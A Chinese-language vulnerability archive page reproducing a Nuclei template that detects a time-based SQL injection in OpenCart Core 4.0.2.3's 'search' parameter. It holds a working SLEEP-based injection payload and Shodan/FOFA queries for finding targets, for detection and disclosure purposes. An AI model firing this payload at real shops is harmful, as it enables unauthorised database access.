---
title: 'opencart-core-sqli: OpenCart Core 4.0.2.3 ''search'' - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: opencart
product: OpenCart Core
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opencart-core-sqli.yaml
biupoc_url: https://poc.biu.life/ti/2kv4VoSwQoFZ87n3mjQretRQmU_MRyuaJbjgRN_MbIy_1qFgzZyDnpjeFfoqjmJQXCqaLasBUMoCOynaRxN-HL1C-WRC9t7CKEA6iunwKeA4PF0EW6c
references:
- https://www.exploit-db.com/exploits/51940
- https://www.vulncheck.com/advisories/opencart-core-sql-injection-via-search-parameter
- https://nvd.nist.gov/vuln/detail/CVE-2024-58341
- https://github.com/advisories/GHSA-rchp-2wh9-pwpw
- https://security.snyk.io/vuln/SNYK-PHP-OPENCARTOPENCART-15798285
- https://privdayz.com/exploits/opencart-core-4-0-2-3-search-sqli/
- https://www.sentinelone.com/vulnerability-database/cve-2024-58341/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/opencart-core-sqli.yaml
---

# opencart-core-sqli: OpenCart Core 4.0.2.3 'search' - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2kv4VoSwQoFZ87n3mjQretRQmU_MRyuaJbjgRN_MbIy_1qFgzZyDnpjeFfoqjmJQXCqaLasBUMoCOynaRxN-HL1C-WRC9t7CKEA6iunwKeA4PF0EW6c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenCart Core
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Opencart allows SQL Injection via parameter 'search' in /index.php?route=product/search&search=. Exploiting this issue could allow an attacker to compromise the application, access or modify data, or exploit latent vulnerabilities in the underlying database.

## PoC

```yaml
id: opencart-core-sqli

info:
  name: OpenCart Core 4.0.2.3 'search' - SQL Injection
  author: s4e-io
  severity: high
  description: |
    Opencart allows SQL Injection via parameter 'search' in /index.php?route=product/search&search=. Exploiting this issue could allow an attacker to compromise the application, access or modify data, or exploit latent vulnerabilities in the underlying database.
  reference:
    - https://www.exploit-db.com/exploits/51940
    - https://cxsecurity.com/issue/WLB-2024040004
  classification:
    cpe: cpe:2.3:a:opencart:opencart:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    max-request: 2
    shodan-query: title:"OpenCart"
    fofa-query: icon_hash="-1443008128"
    product: opencart
    vendor: opencart
  tags: time-based-sqli,opencart,sqli,vuln
flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: dsl
        dsl:
          - 'contains(header, "OCSESSID=")'
          - 'contains_any(body, "opencart.com", "OpenCart is open source", "content=\"OpenCart")'
        condition: or
        internal: true

  - raw:
      - |
        @timeout: 15s
        GET /index.php?route=product/search&search=')+AND+(SELECT+8368+FROM+(SELECT(SLEEP(7)))uUDJ)--+Nabb HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "duration>=7"
          - 'contains(body, "Nabb</title>")'
          - "status_code == 200"
        condition: and
# digest: 4a0a0047304502201d7cb544a713e9d15502cb1d0482a3f1f2759da02ef2bcdc9e4fee44bc50524d022100db4ad97305a34a3182efff37e18de98ea3aa185a96e1828b727a4a68b0643a52:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opencart-core-sqli-opencart-core-4-0-2-3-search-sql-injection.yaml`](../../pocs/2025/2025_opencart-core-sqli-opencart-core-4-0-2-3-search-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/opencart-core-sqli.yaml
- https://www.exploit-db.com/exploits/51940
- https://www.vulncheck.com/advisories/opencart-core-sql-injection-via-search-parameter
- https://nvd.nist.gov/vuln/detail/CVE-2024-58341
- https://github.com/advisories/GHSA-rchp-2wh9-pwpw
- https://security.snyk.io/vuln/SNYK-PHP-OPENCARTOPENCART-15798285
- https://privdayz.com/exploits/opencart-core-4-0-2-3-search-sqli/
- https://www.sentinelone.com/vulnerability-database/cve-2024-58341/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/opencart-core-sqli.yaml
